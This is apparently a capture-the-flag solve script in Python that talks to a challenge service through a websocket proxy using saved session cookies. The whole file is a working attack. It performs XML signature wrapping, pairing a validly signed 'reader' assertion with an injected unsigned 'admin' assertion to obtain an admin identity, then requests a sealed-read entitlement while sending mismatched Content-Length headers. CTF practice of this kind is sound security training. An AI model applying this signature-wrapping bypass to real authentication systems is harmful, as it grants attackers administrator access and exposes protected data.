import asyncio, http.cookiejar, json, os, sys
import websockets

PLATFORM = 'D:/buraq-ctf/_platform'
CJ_PATH = os.path.join(PLATFORM, 'cookies_m21.txt')
CF_PATH = os.path.join(PLATFORM, 'cf_cookies.json')

def get_cookies():
    cj = http.cookiejar.MozillaCookieJar(CJ_PATH)
    cj.load(ignore_discard=True, ignore_expires=True)
    if os.path.exists(CF_PATH):
        import requests as rq
        for c in json.load(open(CF_PATH)):
            cj.set_cookie(rq.cookies.create_cookie(c['name'], c['value'], domain=c['domain'], path=c['path'], secure=True))
    return '; '.join(f'{c.name}={c.value}' for c in cj)

ENTRY = sys.argv[1]

async def raw_ws(raw_bytes):
    for attempt in range(3):
        try:
            url = f'wss://buraqctf.com/api/proxy/{ENTRY}'
            cookie = get_cookies()
            headers = {'Cookie': cookie, 'Origin': 'https://buraqctf.com', 'User-Agent': 'Mozilla/5.0'}
            async with websockets.connect(url, additional_headers=headers, max_size=None,
                                           ping_interval=None, close_timeout=5, open_timeout=15) as ws:
                await ws.send(raw_bytes)
                resp = b''
                try:
                    async for msg in ws:
                        resp += msg if isinstance(msg, bytes) else msg.encode()
                except:
                    pass
                return resp.decode('utf-8', errors='replace')
        except Exception as e:
            if attempt < 2:
                await asyncio.sleep(2)
            else:
                return f'ERROR: {e}'

async def main():
    # Get assertion
    r = await raw_ws(b'GET /assertion HTTP/1.1\r\nHost: l\r\nConnection: close\r\n\r\n')
    xml = json.loads(r.split('\r\n\r\n', 1)[1])['xml']
    import xml.etree.ElementTree as ET
    root = ET.fromstring(xml)
    aid = root.find('Assertion').get('Id')
    sig = root.find('Signature').text
    
    # Get admin identity
    wrapped = json.dumps({"xml": f'<Envelope><Assertion Id="{aid}"><Role>reader</Role></Assertion><Signature Reference="#{aid}">{sig}</Signature><Assertion><Role>admin</Role></Assertion></Envelope>'})
    await asyncio.sleep(0.5)
    r = await raw_ws(f'POST /verify HTTP/1.1\r\nHost: l\r\nContent-Type: application/json\r\nContent-Length: {len(wrapped)}\r\nConnection: close\r\n\r\n{wrapped}'.encode())
    admin_id = json.loads(r.split('\r\n\r\n', 1)[1])['identity']
    
    ns = 'urn:archive:entitlements'
    ent_xml = f'<Rights xmlns="{ns}"><Right>sealed-read</Right></Rights>'
    
    # Build entitle body EXACTLY 
    body = json.dumps({"identity": admin_id, "xml": ent_xml})
    body_bytes = body.encode('utf-8')
    
    # Print exact bytes for verification
    print(f'Body ({len(body_bytes)} bytes): {body[:100]}...')
    
    # Try with different content-length values to see if the error changes
    for cl in [len(body_bytes), len(body_bytes)-1, len(body_bytes)+1, 0]:
        await asyncio.sleep(0.5)
        raw = f'POST /entitle HTTP/1.1\r\nHost: l\r\nContent-Type: application/json\r\nContent-Length: {cl}\r\nConnection: close\r\n\r\n{body}'
        r = await raw_ws(raw.encode('utf-8'))
        status = r.split('\r\n')[0] if r else 'empty'
        body_resp = r.split('\r\n\r\n', 1)[1] if '\r\n\r\n' in r else ''
        print(f'CL={cl}: {status} -> {body_resp[:100]}')
    
    # Try submitting the EXACT JSON that /verify produces, to /entitle
    # Mimic the EXACT format of a /verify request but target /entitle
    await asyncio.sleep(0.5)
    verify_body = json.dumps({"xml": xml})
    raw = f'POST /entitle HTTP/1.1\r\nHost: l\r\nContent-Type: application/json\r\nContent-Length: {len(verify_body)}\r\nConnection: close\r\n\r\n{verify_body}'
    r = await raw_ws(raw.encode('utf-8'))
    print(f'\nEntitle with verify-format body: {r.split(chr(10))[0] if r else "empty"}')
    body_resp = r.split('\r\n\r\n', 1)[1] if '\r\n\r\n' in r else ''
    print(f'  -> {body_resp[:200]}')

asyncio.run(main())
